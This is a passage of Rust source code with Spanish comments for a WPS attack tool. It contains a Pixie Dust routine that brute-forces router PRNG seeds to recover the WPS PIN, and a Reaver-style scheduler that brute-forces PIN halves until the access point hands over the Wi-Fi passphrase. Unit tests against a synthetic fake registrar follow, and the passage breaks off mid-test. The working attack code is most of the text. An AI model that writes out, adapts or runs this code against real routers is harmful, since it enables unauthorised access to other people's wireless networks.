                let y = (self.mt[i] & 0x8000_0000) | (self.mt[(i + 1) % 624] & 0x7fff_ffff);
                self.mt[i] = self.mt[(i + 397) % 624] ^ (y >> 1) ^ if y & 1 != 0 { 0x9908_b0df } else { 0 };
            }
            self.idx = 0;
        }
        let mut y = self.mt[self.idx];
        self.idx += 1;
        y ^= y >> 11;
        y ^= (y << 7) & 0x9d2c_5680;
        y ^= (y << 15) & 0xefc6_0000;
        y ^= y >> 18;
        y
    }
}

/// Flujo de 64 bytes: 32 para la clave privada DH, 16 E-S1 y 16 E-S2.
fn pixie_prng_stream(model: PixiePrng, seed: u64) -> [u8; 64] {
    let mut out = [0u8; 64];
    match model {
        PixiePrng::Sha256Ctr => {
            use sha2::{Digest, Sha256};
            for (i, chunk) in out.chunks_mut(32).enumerate() {
                let mut h = Sha256::new();
                h.update(seed.to_be_bytes());
                h.update((i as u32).to_be_bytes());
                chunk.copy_from_slice(&h.finalize());
            }
        }
        PixiePrng::Mt19937 => {
            let mut rng = Mt19937::new(seed as u32);
            for chunk in out.chunks_mut(4) {
                chunk.copy_from_slice(&rng.next_u32().to_be_bytes());
            }
        }
    }
    out
}

/// Orden del subgrupo generado por g=2 (p es primo seguro): q = (p-1)/2.
fn dh_order() -> BigUint {
    (dh_prime() - 1u32.to_biguint().unwrap()) >> 1
}

/// Semilla de PRNG identificada y PIN recuperado.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PixieSeedHit {
    pub seed: u64,
    pub pin: [u8; 8],
}

/// Busca la semilla del PRNG del AP en `seed_start..seed_start+seed_count`.
/// Para cada semilla reconstruye el flujo (clave privada DH, E-S1, E-S2),
/// compara `g^priv mod p` con `pke` (M1 del AP) y, si coincide, deriva las
/// claves con nuestra privada de registrador y prueba las mitades del PIN
/// contra `e_hash1`/`e_hash2`. `None` si ninguna semilla casa.
#[allow(clippy::too_many_arguments)]
pub fn pixie_recover_from_seeds(
    pke: &[u8; 192],
    pkr: &[u8; 192],
    priv_r: &BigUint,
    nonce_e: &[u8; 16],
    mac_e: &[u8; 6],
    nonce_r: &[u8; 16],
    e_hash1: &[u8; 32],
    e_hash2: &[u8; 32],
    seed_start: u64,
    seed_count: u64,
    model: PixiePrng,
) -> Option<PixieSeedHit> {
    let q = dh_order();
    for seed in seed_start..seed_start.saturating_add(seed_count) {
        let stream = pixie_prng_stream(model, seed);
        let priv_e = BigUint::from_bytes_be(&stream[..32]) % &q;
        if dh_pubkey(&priv_e) != *pke {
            continue;
        }
        let shared = dh_shared(pke, priv_r);
        let keys = derive_keys_from_shared(&shared, nonce_e, mac_e, nonce_r);
        let mut es1 = [0u8; 16];
        let mut es2 = [0u8; 16];
        es1.copy_from_slice(&stream[32..48]);
        es2.copy_from_slice(&stream[48..64]);
        if let Some(pin) = pixie_recover_pin(&keys.authkey, pke, pkr, e_hash1, e_hash2, &es1, &es2) {
            return Some(PixieSeedHit { seed, pin });
        }
    }
    None
}

/// Resultado de un intento WPS PIN que el planificador debe absorber.
/// - `FirstHalfRejected`: M4 rechazó la primera mitad (o no llegó a aceptarla).
/// - `FirstHalfAccepted`: M4 aceptó la primera mitad; el intento sigue con M5/M6.
/// - `SecondHalfRejected`: M6 rechazó la segunda mitad de la misma P1.
/// - `Credential`: M8 devolvió la credencial real (éxito; fin).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PinStep {
    FirstHalfRejected,
    FirstHalfAccepted,
    SecondHalfRejected,
    Credential,
}

/// Planificador determinista del ataque por mitades (equivalente conceptual
/// al bucle de Reaver, sin sus tablas ni código GPL):
/// 1) barre P1 0000..9999 manteniendo una P2 fija (inicial 000);
/// 2) cuando M4 acepta una P1, recorre P2 000..999 con esa P1;
/// 3) si se agotan las 1000 P2, pasa a la siguiente P1;
/// 4) `Credential` termina; al agotar 0000..9999 también termina.
#[derive(Debug, Clone)]
pub struct PinScheduler {
    p1: u16,
    p2: u16,
    start_p2: u16,
    first_half_ok: bool,
    attempts: u64,
    finished: bool,
}

impl Default for PinScheduler {
    fn default() -> Self {
        Self::new()
    }
}

impl PinScheduler {
    pub fn new() -> Self {
        Self::starting_at(0, 0)
    }

    /// Planificador que comienza en `(p1, p2)` (reanudar/range). Los
    /// siguientes P1 vuelven a empezar por `p2=000`. Si el punto inicial está
    /// fuera de rango nace terminado (no inventa candidatos).
    pub fn starting_at(p1: u16, p2: u16) -> Self {
        let out_of_range = p1 > 9999 || p2 > 999;
        Self {
            p1: p1.min(9999),
            p2: p2.min(999),
            start_p2: 0,
            first_half_ok: false,
            attempts: 0,
            finished: out_of_range,
        }
    }

    pub fn p1(&self) -> u16 { self.p1 }
    pub fn p2(&self) -> u16 { self.p2 }

    pub fn attempts(&self) -> u64 {
        self.attempts
    }

    pub fn is_finished(&self) -> bool {
        self.finished
    }

    pub fn first_half_ok(&self) -> bool {
        self.first_half_ok
    }

    /// Siguiente PIN a probar; `None` si el espacio se agotó o ya hubo éxito.
    pub fn current(&self) -> Option<[u8; 8]> {
        if self.finished {
            None
        } else {
            wps_pin_from_halves(self.p1, self.p2)
        }
    }

    /// Recorre P1/P2 reintentando solo lo necesario (equivalente conceptual al
    /// bucle de PIN de Reaver, sin tablas ni código GPL). `attempt` encapsula
    /// el intercambio real M1–M8 de UN PIN. Decide el siguiente PIN o para:
    /// - primera mitad rechazada -> siguiente P1 (conservando la P2 inicial);
    /// - segunda mitad rechazada -> siguiente P2 de la misma P1;
    /// - `Credential` -> fin con la PSK real de M8;
    /// - `Locked`/`Aborted` -> fin honesto sin avanzar como si fuera rechazo.
    ///
    /// `max_attempts == 0` no impone tope salvo el espacio del planificador.
    /// `attempts` en el resultado = PINs realmente probados (incluido el que
    /// provocó success/lockout/abort).
    pub fn run_pin_loop<F>(
        scheduler: &mut PinScheduler,
        max_attempts: u64,
        mut attempt: F,
    ) -> PinLoopStop
    where
        F: FnMut(&[u8; 8]) -> PinAttemptOutcome,
    {
        loop {
            if scheduler.is_finished() {
                return PinLoopStop::Exhausted { attempts: scheduler.attempts() };
            }
            if max_attempts > 0 && scheduler.attempts() >= max_attempts {
                return PinLoopStop::MaxAttempts { attempts: scheduler.attempts() };
            }
            let Some(pin) = scheduler.current() else {
                return PinLoopStop::Exhausted { attempts: scheduler.attempts() };
            };
            match attempt(&pin) {
                PinAttemptOutcome::Credential(cred) => {
                    scheduler.on_pin_step(PinStep::Credential);
                    return PinLoopStop::Credential { attempts: scheduler.attempts(), credential: cred };
                }
                PinAttemptOutcome::FirstHalfRejected(c) => {
                    if c == CFG_SETUP_LOCKED {
                        return PinLoopStop::Locked { attempts: scheduler.attempts() + 1, cfg_error: c };
                    }
                    scheduler.on_pin_step(PinStep::FirstHalfRejected);
                }
                PinAttemptOutcome::SecondHalfRejected(c) => {
                    if c == CFG_SETUP_LOCKED {
                        return PinLoopStop::Locked { attempts: scheduler.attempts() + 1, cfg_error: c };
                    }
                    scheduler.on_pin_step(PinStep::FirstHalfAccepted);
                    scheduler.on_pin_step(PinStep::SecondHalfRejected);
                }
                PinAttemptOutcome::Locked(c) => {
                    return PinLoopStop::Locked { attempts: scheduler.attempts() + 1, cfg_error: c };
                }
                PinAttemptOutcome::Cancelled => {
                    return PinLoopStop::Cancelled { attempts: scheduler.attempts() + 1 };
                }
                PinAttemptOutcome::PinConfirmed(pin) => {
                    return PinLoopStop::PinConfirmed { attempts: scheduler.attempts() + 1, pin };
                }
                PinAttemptOutcome::Inconclusive(reason) => {
                    return PinLoopStop::Aborted { attempts: scheduler.attempts() + 1, reason };
                }
            }
        }
    }

    fn advance_p1(&mut self) {
        self.first_half_ok = false;
        self.p2 = self.start_p2;
        if self.p1 >= 9999 {
            self.finished = true;
        } else {
            self.p1 += 1;
        }
    }

    pub fn on_pin_step(&mut self, step: PinStep) {
        if self.finished {
            return;
        }
        match step {
            PinStep::Credential => {
                self.attempts += 1;
                self.finished = true;
            }
            PinStep::FirstHalfRejected => {
                self.attempts += 1;
                self.advance_p1();
            }
            PinStep::FirstHalfAccepted => {
                // M4 ok con la P2 actual; el siguiente paso natural es M5/M6
                // sobre el mismo PIN. Si falla, SecondHalfRejected avanza P2.
                self.first_half_ok = true;
            }
            PinStep::SecondHalfRejected => {
                self.attempts += 1;
                if !self.first_half_ok {
                    // No debería ocurrir sin M4 aceptado; no quedarse pegado.
                    self.advance_p1();
                } else if self.p2 >= 999 {
                    self.advance_p1();
                } else {
                    self.p2 += 1;
                }
            }
        }
    }
}

/// Resultado de UN intento de PIN a nivel de protocolo (sin USB): lo que el
/// transporte debe clasificar tras el intercambio M1–M8.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PinAttemptOutcome {
    FirstHalfRejected(u16),
    SecondHalfRejected(u16),
    Credential(Credential),
    Locked(u16),
    /// El usuario pidió Detener: parada limpia, no es un PIN incorrecto.
    Cancelled,
    /// El AP aceptó las dos mitades del PIN (M4+M6) pero no llegó M8/PSK.
    /// El PIN es real; el bucle debe parar y reportarlo, no probar otros.
    PinConfirmed([u8; 8]),
    /// Timeout/transporte/cripto inesperada: NO demuestra PIN incorrecto; el
    /// bucle debe parar en vez de quemar intentos a ciegas.
    Inconclusive(String),
}

/// Fin del bucle de PIN (siempre honesto: solo `Credential` es éxito).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PinLoopStop {
    Credential { attempts: u64, credential: Credential },
    Exhausted { attempts: u64 },
    MaxAttempts { attempts: u64 },
    Locked { attempts: u64, cfg_error: u16 },
    Cancelled { attempts: u64 },
    /// PIN confirmado (M4+M6) sin PSK/M8: se para el bucle y se reporta el PIN.
    PinConfirmed { attempts: u64, pin: [u8; 8] },
    Aborted { attempts: u64, reason: String },
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn aes128_fips197_vector() {
        // FIPS-197 Appendix B: clave 000102...0f, pt 00112233...eeff.
        let key: [u8; 16] = [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15];
        let pt: [u8; 16] = [0x00, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff];
        let ct_expected: [u8; 16] = [0x69, 0xc4, 0xe0, 0xd8, 0x6a, 0x7b, 0x04, 0x30, 0xd8, 0xcd, 0xb7, 0x80, 0x70, 0xb4, 0xc5, 0x5a];
        let aes = Aes128::new(&key);
        assert_eq!(aes.encrypt_block(&pt), ct_expected);
        assert_eq!(aes.decrypt_block(&ct_expected), pt);
    }

    #[test]
    fn encr_settings_roundtrip_and_tamper() {
        let kek = [0x42u8; 16];
        let iv = [0x07u8; 16];
        let plain = wps_attr(TAG_E_SNONCE1, &[9u8; 16]);
        let enc = encrypt_settings(&kek, &iv, &plain);
        assert_eq!(enc.len() % 16, 0);
        assert_eq!(decrypt_settings(&kek, &enc).as_deref(), Some(plain.as_slice()));
        // Manipulación de un byte del cifrado rompe el padding o el plain.
        let mut bad = enc.clone();
        bad[20] ^= 0xFF;
        assert_ne!(decrypt_settings(&kek, &bad), Some(plain.clone()));
        assert!(decrypt_settings(&kek, &enc[..20]).is_none());
    }

    #[test]
    fn wps_pin_from_halves_generates_valid_pins() {
        // (p1, p2, pin ASCII esperado = p1(4) + p2(3) + checksum(1))
        let test_cases: [(u16, u16, &str); 3] = [
            (0, 0, "00000000"),    // prefix 0000000 -> checksum 0
            (1234, 567, "12345670"), // prefix 1234567 -> checksum 0
            (9999, 999, "99999995"), // prefix 9999999 -> checksum 5
        ];
        for (p1, p2, expected) in test_cases {
            let pin = wps_pin_from_halves(p1, p2).unwrap();
            let pin_str = std::str::from_utf8(&pin).unwrap();
            assert_eq!(pin_str, expected, "PIN {}:{} inesperado", p1, p2);
            let prefix = p1 as u32 * 1000 + p2 as u32;
            let c = wps_pin_checksum(prefix);
            assert_eq!(pin[7], b'0' + (c as u8), "checksum incorrecto para PIN {}", pin_str);
        }
        assert!(wps_pin_from_halves(10_000, 0).is_none());
        assert!(wps_pin_from_halves(0, 1000).is_none());
    }

    #[test]
    fn pin_scheduler_advances_correctly() {
        let mut sched = PinScheduler::starting_at(0, 0);
        assert_eq!((sched.p1(), sched.p2()), (0, 0));

        // FirstHalfRejected: avanza P1, P2 vuelve a start_p2
        sched.on_pin_step(PinStep::FirstHalfRejected);
        assert_eq!((sched.p1(), sched.p2()), (1, 0));
        sched.on_pin_step(PinStep::FirstHalfRejected);
        assert_eq!((sched.p1(), sched.p2()), (2, 0));

        // FirstHalfAccepted: marca primera mitad ok, no avanza
        sched.on_pin_step(PinStep::FirstHalfAccepted);
        assert_eq!((sched.p1(), sched.p2()), (2, 0));
        assert!(sched.first_half_ok());

        // SecondHalfRejected con first_half_ok: avanza P2 dentro de la misma P1
        sched.on_pin_step(PinStep::SecondHalfRejected);
        assert_eq!((sched.p1(), sched.p2()), (2, 1));
        sched.on_pin_step(PinStep::SecondHalfRejected);
        assert_eq!((sched.p1(), sched.p2()), (2, 2));

        // Al agotar P2 (999), SecondHalfRejected pasa a la siguiente P1
        let mut sched2 = PinScheduler::starting_at(5, 0);
        sched2.on_pin_step(PinStep::FirstHalfAccepted);
        for _ in 0..999 {
            sched2.on_pin_step(PinStep::SecondHalfRejected);
        }
        assert_eq!((sched2.p1(), sched2.p2()), (5, 999));
        sched2.on_pin_step(PinStep::SecondHalfRejected); // P2==999 => avanza P1
        assert_eq!((sched2.p1(), sched2.p2()), (6, 0));
        assert!(!sched2.first_half_ok());

        // Credential: termina
        sched.on_pin_step(PinStep::Credential);
        assert!(sched.is_finished());
        assert_eq!(sched.attempts(), 5); // 2 FirstHalfRejected + 2 SecondHalfRejected + 1 Credential
    }

    #[test]
    fn pin_scheduler_exhaustion() {
        // starting_at(10000, 0) está fuera de rango -> nace terminado
        let sched = PinScheduler::starting_at(10_000, 0);
        assert!(sched.is_finished());
        assert!(sched.current().is_none());

        // advance_p1() agota al llegar a p1==9999 (no incrementa más)
        let mut sched2 = PinScheduler::starting_at(9998, 0);
        assert!(!sched2.is_finished());
        sched2.advance_p1(); // p1 -> 9999
        assert!(!sched2.is_finished());
        assert_eq!(sched2.p1(), 9999);
        sched2.advance_p1(); // p1==9999 => finished
        assert!(sched2.is_finished());
        assert_eq!(sched2.p1(), 9999);
        assert_eq!(sched2.p2(), 0);
    }

    #[test]
    fn pin_scheduler_current_returns_pin() {
        let sched = PinScheduler::starting_at(12, 34);
        let pin = sched.current().unwrap();
        let pin_str = std::str::from_utf8(&pin).unwrap();
        // formato ASCII: p1(4) + p2(3) + checksum(1)
        assert!(pin_str.starts_with("0012"), "P1 esperado 0012, got {}", pin_str);
        assert_eq!(&pin_str[4..7], "034", "P2 esperado 034, got {}", pin_str);
        let expected = wps_pin_from_halves(12, 34).unwrap();
        assert_eq!(pin, expected);
    }

    #[test]
    fn wps_pin_checksum_algorithm() {
        // prefijo de 7 dígitos -> checksum (dígito 8)
        assert_eq!(wps_pin_checksum(0), 0, "checksum de 0000000");
        assert_eq!(wps_pin_checksum(1234567), 0, "checksum de 1234567");
        assert_eq!(wps_pin_checksum(9999999), 5, "checksum de 9999999");
    }

    #[test]
    fn m2d_parse_and_wsc_ack_message() {
        let en = [0x11u8; 16];
        let rn = [0x22u8; 16];
        let mut m2d = Vec::new();
        m2d.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
        m2d.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M2D]));
        m2d.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &en));
        m2d.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, &rn));
        m2d.extend_from_slice(&wps_attr(TAG_CONFIG_ERROR, &0u16.to_be_bytes()));
        let info = parse_m2d(&m2d).expect("M2D valido");
        assert_eq!(info.enrollee_nonce, en);
        assert_eq!(info.registrar_nonce, rn);
        assert_eq!(info.config_error, 0);

        let ack = wps_build_wsc_ack(&info.enrollee_nonce, &info.registrar_nonce);
        let tlvs = wps_parse_tlvs(&ack);
        assert_eq!(wps_attr_get(&tlvs, TAG_VERSION), Some(&[0x10u8][..]));
        assert_eq!(wps_attr_get(&tlvs, TAG_MSG_TYPE), Some(&[MSG_WSC_ACK][..]));
        assert_eq!(wps_attr_get(&tlvs, TAG_ENROLLEE_NONCE), Some(&en[..]));
        assert_eq!(wps_attr_get(&tlvs, TAG_REGISTRAR_NONCE), Some(&rn[..]));
        assert_eq!(
            wps_attr_get(&tlvs, 0x1049),
            Some(&[0x00, 0x37, 0x2A, 0x00, 0x01, 0x20][..])
        );

        let done = wps_build_wsc_done(&en, &rn);
        let dt = wps_parse_tlvs(&done);
        assert_eq!(wps_attr_get(&dt, TAG_MSG_TYPE), Some(&[MSG_WSC_DONE][..]));
        assert_eq!(wps_attr_get(&dt, TAG_ENROLLEE_NONCE), Some(&en[..]));
        assert_eq!(wps_attr_get(&dt, TAG_REGISTRAR_NONCE), Some(&rn[..]));

        let mut not_m2d = Vec::new();
        not_m2d.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M2]));
        assert_eq!(parse_m2d(&not_m2d), Err(WpsError::BadMsgType(MSG_M2)));
        assert_eq!(parse_m2d(&[]), Err(WpsError::BadMsgType(0)));
    }

    #[test]
    fn m2d_ack_then_m2_still_completes_flow() {
        let mac_e = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];
        let mut session = EnrolleeSession::new(mac_e, [0xAA; 16], [0x11; 16], BigUint::from(424243u32));
        let reg = registrar_with_pin(*b"12345670");
        let m1 = session.build_m1();
        let mut m2d = Vec::new();
        m2d.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
        m2d.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M2D]));
        m2d.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &session.nonce_e));
        m2d.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, &reg.nonce_r));
        m2d.extend_from_slice(&wps_attr(TAG_CONFIG_ERROR, &0u16.to_be_bytes()));
        let info = parse_m2d(&m2d).expect("M2D valido");
        let ack = wps_build_wsc_ack(&info.enrollee_nonce, &info.registrar_nonce);
        assert_eq!(
            wps_attr_get(&wps_parse_tlvs(&ack), TAG_REGISTRAR_NONCE),
            Some(&reg.nonce_r[..])
        );
        // Tras contestar el M2D con WSC_ACK, un M2 ordinario completa M1-M8.
        let m2 = reg.build_m2(&session, &m1);
        session.process_m2(&m2, &m1, b"12345670").unwrap();
        let m3 = session.build_m3(&m2, [0x66; 16], [0x77; 16]).unwrap();
        let m4 = reg.build_m4(&session, &m3);
        session.process_m4(&m4, &m3).unwrap();
        let m5 = session.build_m5(&m4, &[0x88; 16]).unwrap();
        let m6 = reg.build_m6(&session, &m5);
        session.process_m6(&m6, &m5).unwrap();
        let m7 = session.build_m7(&m6, &[0x99; 16]).unwrap();
        let m8 = reg.build_m8(&session, &m7);
        let cred = session.process_m8(&m8, &m7).unwrap();
        assert_eq!(cred.psk, b"test-pass-123");
    }

    // ── Registrador sintético (lado AP) para el flujo completo ──────────────
    struct FakeRegistrar {
        mac_r: [u8; 6],
        nonce_r: [u8; 16],
        uuid_r: [u8; 16],
        privk_r: BigUint,
        pub_r: [u8; 192],
        pin: [u8; 8],
        rs1: [u8; 16],
        rs2: [u8; 16],
        iv: [u8; 16],
    }

    impl FakeRegistrar {
        fn keys_for(&self, e: &EnrolleeSession) -> DerivedKeys {
            let shared = dh_shared(&e.pub_e, &self.privk_r);
            derive_keys_from_shared(&shared, &e.nonce_e, &e.mac_e, &self.nonce_r)
        }
        fn build_m2(&self, e: &EnrolleeSession, m1: &[u8]) -> Vec<u8> {
            let keys = self.keys_for(e);
            let mut m = Vec::new();
            m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
            m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M2]));
            m.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &e.nonce_e));
            m.extend_from_slice(&wps_attr(TAG_REGISTRAR_NONCE, &self.nonce_r));
            m.extend_from_slice(&wps_attr(0x1048, &self.uuid_r));
            m.extend_from_slice(&wps_attr(TAG_PUBLIC_KEY, &self.pub_r));
            m.extend_from_slice(&wps_attr(0x1004, &0x0022u16.to_be_bytes()));
            m.extend_from_slice(&wps_attr(0x1010, &0x000Cu16.to_be_bytes()));
            m.extend_from_slice(&wps_attr(TAG_CONFIG_ERROR, &0u16.to_be_bytes()));
            append_authenticator(&keys.authkey, m1, &mut m);
            m
        }
        fn encr(&self, keys: &DerivedKeys, plain_in: &[u8]) -> Vec<u8> {
            let mut plain = plain_in.to_vec();
            let kwa = hmac_sha256(&keys.authkey, &[&plain]);
            plain.extend_from_slice(&wps_attr(TAG_KEY_WRAP_AUTH, &kwa[..8]));
            encrypt_settings(&keys.kek, &self.iv, &plain)
        }
        fn build_m4(&self, e: &EnrolleeSession, m3: &[u8]) -> Vec<u8> {
            let keys = self.keys_for(e);
            let (psk1, psk2) = derive_psk_halves(&keys.authkey, &self.pin);
            let rh1 = hmac_sha256(&keys.authkey, &[&self.rs1, &psk1, &e.pub_e, &self.pub_r]);
            let rh2 = hmac_sha256(&keys.authkey, &[&self.rs2, &psk2, &e.pub_e, &self.pub_r]);
            let plain = wps_attr(TAG_R_SNONCE1, &self.rs1);
            let enc = self.encr(&keys, &plain);
            let mut m = Vec::new();
            m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
            m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M4]));
            m.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &e.nonce_e));
            m.extend_from_slice(&wps_attr(TAG_R_HASH1, &rh1));
            m.extend_from_slice(&wps_attr(TAG_R_HASH2, &rh2));
            m.extend_from_slice(&wps_attr(TAG_ENCR_SETTINGS, &enc));
            append_authenticator(&keys.authkey, m3, &mut m);
            m
        }
        fn build_m6(&self, e: &EnrolleeSession, m5: &[u8]) -> Vec<u8> {
            let keys = self.keys_for(e);
            let plain = wps_attr(TAG_R_SNONCE2, &self.rs2);
            let enc = self.encr(&keys, &plain);
            let mut m = Vec::new();
            m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
            m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M6]));
            m.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &e.nonce_e));
            m.extend_from_slice(&wps_attr(TAG_ENCR_SETTINGS, &enc));
            append_authenticator(&keys.authkey, m5, &mut m);
            m
        }
        fn build_m8(&self, e: &EnrolleeSession, m7: &[u8]) -> Vec<u8> {
            let keys = self.keys_for(e);
            let mut cred = Vec::new();
            cred.extend_from_slice(&wps_attr(TAG_NETWORK_INDEX, &[1]));
            cred.extend_from_slice(&wps_attr(TAG_SSID, b"La Fory 3H"));
            cred.extend_from_slice(&wps_attr(TAG_AUTH_TYPE, &0x0020u16.to_be_bytes()));
            cred.extend_from_slice(&wps_attr(TAG_ENCR_TYPE, &0x0008u16.to_be_bytes()));
            cred.extend_from_slice(&wps_attr(TAG_NETWORK_KEY_INDEX, &[1]));
            cred.extend_from_slice(&wps_attr(TAG_NETWORK_KEY, b"test-pass-123"));
            cred.extend_from_slice(&wps_attr(TAG_MAC_ADDR, &self.mac_r));
            let plain = wps_attr(TAG_CRED, &cred);
            let enc = self.encr(&keys, &plain);
            let mut m = Vec::new();
            m.extend_from_slice(&wps_attr(TAG_VERSION, &[0x10]));
            m.extend_from_slice(&wps_attr(TAG_MSG_TYPE, &[MSG_M8]));
            m.extend_from_slice(&wps_attr(TAG_ENROLLEE_NONCE, &e.nonce_e));
            m.extend_from_slice(&wps_attr(TAG_ENCR_SETTINGS, &enc));
            append_authenticator(&keys.authkey, m7, &mut m);
            m
        }
        /// Verifica E-Hash correspondiente a la sal revelada (lado AP).
        fn verify_e_hash(&self, e: &EnrolleeSession, m3: &[u8], es: &[u8; 16], first: bool) -> bool {
            let keys = self.keys_for(e);
            let (psk1, psk2) = derive_psk_halves(&keys.authkey, &self.pin);
            let (psk, tag) = if first { (&psk1, TAG_E_HASH1) } else { (&psk2, TAG_E_HASH2) };
            let tlvs = wps_parse_tlvs(m3);
            let Some(peer) = wps_attr_get(&tlvs, tag) else { return false };
            let expect = hmac_sha256(&keys.authkey, &[es, psk, &e.pub_e, &self.pub_r]);
            expect.as_slice() == peer
        }
    }

    fn run_flow(enrollee_pin: &[u8; 8]) -> Result<Credential, WpsError> {
        let mac_e = [0x02, 0x11, 0x22, 0x33, 0x44, 0x55];
        let mut session = EnrolleeSession::new(
            mac_e,
            [0xAA; 16],
            [0x11; 16],
            BigUint::from(424243u32),
        );
        let reg = FakeRegistrar {
            mac_r: [0xD8, 0xA7, 0x56, 0x31, 0xBF, 0x13],
            nonce_r: [0x22; 16],
            uuid_r: [0xBB; 16],
            privk_r: BigUint::from(987654u32),
            pub_r: dh_pubkey(&BigUint::from(987654u32)),
            pin: *b"12345670",
            rs1: [0x33; 16],
            rs2: [0x44; 16],
            iv: [0x55; 16],
        };
        let m1 = session.build_m1();
        let m2 = reg.build_m2(&session, &m1);
        session.process_m2(&m2, &m1, enrollee_pin)?;
        let m3 = session.build_m3(&m2, [0x66; 16], [0x77; 16])?;
        let m4 = reg.build_m4(&session, &m3);
        session.process_m4(&m4, &m3)?;
        assert!(reg.verify_e_hash(&session, &m3, &session.es1(), true) || enrollee_pin[..4] != reg.pin[..4]);
        let m5 = session.build_m5(&m4, &[0x88; 16])?;
        let m6 = reg.build_m6(&session, &m5);
        session.process_m6(&m6, &m5)?;
        let m7 = session.build_m7(&m6, &[0x99; 16])?;
        let m8 = reg.build_m8(&session, &m7);
        let cred = session.process_m8(&m8, &m7)?;
        Ok(cred)
    }

    #[test]
    fn synthetic_full_flow_gets_psk() {
        let cred = run_flow(b"12345670").expect("flujo completo con PIN correcto");
        assert_eq!(cred.ssid, "La Fory 3H");
        assert_eq!(cred.psk, b"test-pass-123");
        assert_eq!(cred.auth_type, 0x0020);
    }

    #[test]
    fn pixie_recovers_pin_from_m1_m2_m3_m5_m7() {
        let (session, reg, e1, e2, authkey, es1, es2) = pixie_fixture(*b"12345670");
        let recovered = pixie_recover_pin(&authkey, &session.pub_e, &reg.pub_r, &e1, &e2, &es1, &es2)
            .expect("Pixie debe recuperar el PIN de la captura");
        assert_eq!(recovered, *b"12345670");
    }

    #[test]
    fn registrar_session_loopback_and_pixie() {
        let pin = *b"12345670";
        let mut e = EnrolleeSession::new(
            [0x02, 0x11, 0x22, 0x33, 0x44, 0x55],
            [0xAA; 16],
            [0x11; 16],
            BigUint::from(424243u32),
        );
        let mut r = RegistrarSession::new(
            [0xD8, 0xA7, 0x56, 0x31, 0xBF, 0x13],
            [0xBB; 16],
            [0x22; 16],
            BigUint::from(987654u32),
            &pin,
        );
        let m1 = e.build_m1();
        r.process_m1(&m1).expect("M1 registrador");
        let m2 = r.build_m2(&m1).expect("M2 registrador");
        e.process_m2(&m2, &m1, &pin).expect("M2 enrollee");
        let (e_s1, e_s2) = ([0x66u8; 16], [0x77u8; 16]);
        let (r_s1, r_s2) = ([0x67u8; 16], [0x78u8; 16]);
        let m3 = e.build_m3(&m2, e_s1, e_s2).expect("M3 enrollee");
        r.process_m3(&m3, &m2).expect("M3 registrador");
        let m4 = r.build_m4(&m3, r_s1, r_s2, &[0x55u8; 16]).expect("M4 registrador");
        e.process_m4(&m4, &m3).expect("M4 enrollee");
        let m5 = e.build_m5(&m4, &[0x88u8; 16]).expect("M5 enrollee");
        r.process_m5(&m5, &m4).expect("M5 registrador");
        let m6 = r.build_m6(&m5, r_s2, &[0x66u8; 16]).expect("M6 registrador");
        e.process_m6(&m6, &m5).expect("M6 enrollee");
        let m7 = e.build_m7(&m6, &[0x99u8; 16]).expect("M7 enrollee");
        r.process_m7(&m7, &m6).expect("M7 registrador");

        let (pke, pkr, h1, h2, auth, es1, es2) = r.pixie_inputs();
        let recovered = pixie_recover_pin(&auth, &pke, &pkr, &h1, &h2, &es1, &es2)
            .expect("Pixie debe recuperar el PIN del loopback registrador");
        assert_eq!(recovered, pin);

        let mut cred = Vec::new();
        cred.extend_from_slice(&wps_attr(TAG_NETWORK_INDEX, &[1]));
        cred.extend_from_slice(&wps_attr(TAG_SSID, b"La Fory 3H"));
        cred.extend_from_slice(&wps_attr(TAG_AUTH_TYPE, &0x0020u16.to_be_bytes()));
        cred.extend_from_slice(&wps_attr(TAG_ENCR_TYPE, &0x0008u16.to_be_bytes()));
        cred.extend_from_slice(&wps_attr(TAG_NETWORK_KEY_INDEX, &[1]));
        cred.extend_from_slice(&wps_attr(TAG_NETWORK_KEY, b"test-pass-123"));
        cred.extend_from_slice(&wps_attr(TAG_MAC_ADDR, &r.mac_r));
        let m8 = r.build_m8(&m7, &cred, &[0xAAu8; 16]).expect("M8 registrador");
        let got = e.process_m8(&m8, &m7).expect("M8 enrollee");
        assert_eq!(got.psk, b"test-pass-123");
        assert_eq!(got.ssid, "La Fory 3H");
    }

    #[test]
    fn brute_force_recovers_pin_from_m4_m6() {
        // El AP (registrador) conoce el PIN real; el enrollee arranca con uno
        // falso. R-Hash1/2 del M4/M6 permiten recuperar P1/P2 offline y
        // completar M7/M8 hasta la PSK real.
        let pin = *b"12345670";
        let wrong = *b"00000000";
        let mut e = EnrolleeSession::new(
            [0x02, 0x11, 0x22, 0x33, 0x44, 0x55],
            [0xAA; 16],
            [0x11; 16],
            BigUint::from(424243u32),
        );
        let mut r = RegistrarSession::new(
            [0xD8, 0xA7, 0x56, 0x31, 0xBF, 0x13],
            [0xBB; 16],
            [0x22; 16],
            BigUint::from(987654u32),
            &pin,
        );
        let m1 = e.build_m1();
        r.process_m1(&m1).expect("M1 registrador");
